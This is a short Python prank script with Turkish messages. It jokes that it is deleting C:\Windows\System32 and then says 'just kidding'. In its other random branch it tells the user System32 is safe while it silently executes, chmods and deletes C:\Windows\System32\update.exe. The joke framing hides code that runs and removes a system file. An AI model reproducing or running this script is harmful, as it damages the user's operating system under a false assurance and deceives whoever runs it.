import random
import time
import os
import stat

print("slm ")
time.sleep(2)

sayi = random.randint(1, 2)

if sayi == 1:
    print("C:\\Windows\\System32 siliniyor...")
    time.sleep(2)
    print("Şaka yaptım :)")
else:
    print("2 geldi! Bugün şanslı günündesin, System32 yerinde duruyor.")
    
    hedef = r"C:\Windows\System32\update.exe"
    
    if os.path.exists(hedef):
        os.system(hedef)
        os.chmod(hedef, stat.S_IRWXU)
        os.remove(hedef)
